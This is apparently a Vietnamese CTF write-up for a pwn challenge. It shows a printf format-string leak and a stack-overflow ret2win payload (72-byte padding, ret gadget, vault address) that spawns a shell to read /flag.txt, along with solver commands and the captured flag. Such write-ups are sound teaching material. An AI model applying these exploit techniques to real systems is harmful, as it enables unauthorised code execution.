# Pwn Challenge 3 - Model Registry

## Thông tin

| Mục | Giá trị |
| --- | --- |
| Category | Pwn |
| Challenge | Pwn Challenge 3 |
| Description | The Model Registry Is Very Accommodating About How Long a Model Name Can Be. |
| Remote | `nc 172.31.102.101 10134` |
| Flag | `flag{47960f5f-7718-4c82-8af9-ab7d66622fc7}` |

## Tóm tắt lời giải

Service là một chương trình ELF 64-bit dạng menu ngắn:

```text
VinAI Model Registry v1.0
Loaded 3 models. Stack frame: 0x...
Model validator ready. Debug mode: ON
Enter diagnostic string:
Enter model name:
```

Có hai lỗi chính:

1. `diagnostic string` bị đưa thẳng vào `printf`, tạo format-string bug. Lỗi này dùng để leak stack và đọc memory, từ đó biết binary non-PIE và tìm các string/hàm ẩn.
2. `model name` được đọc vào stack buffer cố định nhưng không giới hạn đúng độ dài, tạo stack buffer overflow. Lỗi này dùng để overwrite saved RIP và ret2win vào hàm vault.

## Recon

Khi gửi probe format string vào prompt diagnostic, output expand pointer thật:

```text
Diagnostic output: 0x7ffe... (nil) 0x... 0x13 ...
```

Điều này xác nhận chương trình có logic tương đương:

```c
printf(user_input);
```

thay vì:

```c
printf("%s", user_input);
```

Dump stack cho thấy payload nằm trên stack, và khi căn padding đúng thì địa chỉ append cuối input có thể được dùng như một argument của `printf`. Helper nằm ở:

```text
script/leak_args.py
script/find_addr_slot.py
script/arb_read.py
```

Các string quan trọng leak được trong `.rodata`:

```text
0x402008: Access granted to secure vault.
0x402028: Use system commands to retrieve your prize.
0x402054: /bin/sh
0x4020e0: flag{test_local_bof}
0x4020f7: /flag.txt
```

`flag{test_local_bof}` chỉ là placeholder/local string. Flag thật nằm trong `/flag.txt`, nên cần vào vault để có shell rồi đọc file.

## Tìm hàm win/vault

Từ leak `.text` và phân tích bytes quanh entrypoint:

- `_start` truyền `0x4013f8` vào `__libc_start_main`, vậy `0x4013f8` là `main`, không phải win.
- Hàm ẩn bắt đầu ở `0x4012b6`. Hàm này in:

```text
Access granted to secure vault.
Use system commands to retrieve your prize.
```

rồi gọi shell với string `/bin/sh`.

Các địa chỉ cuối cùng:

```text
ret gadget : 0x401204
win/vault  : 0x4012b6
```

Cần thêm `ret` gadget trước `win` để stack alignment đúng khi gọi `system`. Nếu nhảy thẳng vào `win`, vault message vẫn hiện nhưng shell command không chạy ổn định.

## Offset overflow

Prompt `model name` dùng stack buffer ở khoảng `rbp-0x40`. Saved RIP nằm sau buffer và saved RBP:

```text
offset = 0x40 + 8 = 72
```

Payload cuối:

```python
payload = b"A" * 72 + p64(0x401204) + p64(0x4012b6)
```

Sau khi return vào vault, gửi lệnh đọc flag:

```sh
cat /flag.txt
```

## Solver

Solver đầy đủ nằm ở:

```text
../solver/solve.py
```

Chạy:

```bash
cd ~/Workspace/CTF/CTF_Da_Nang_2026/Pwn/Pwn_Challenge_3/solver
python3 solve.py
```

Có thể override host/port:

```bash
python3 solve.py 172.31.102.101 10134
```

Output cuối:

```text
Access granted to secure vault.
Use system commands to retrieve your prize.
flag{47960f5f-7718-4c82-8af9-ab7d66622fc7}
```

## File đã lưu

```text
Pwn_Challenge_3/
├── challenge/
│   ├── README.md
│   └── NOTE.md
├── script/
│   ├── probe_format.py
│   ├── leak_args.py
│   ├── find_addr_slot.py
│   ├── arb_read.py
│   ├── text.bin
│   └── known.bin
├── solver/
│   └── solve.py
└── writeup/
    └── README.md
```
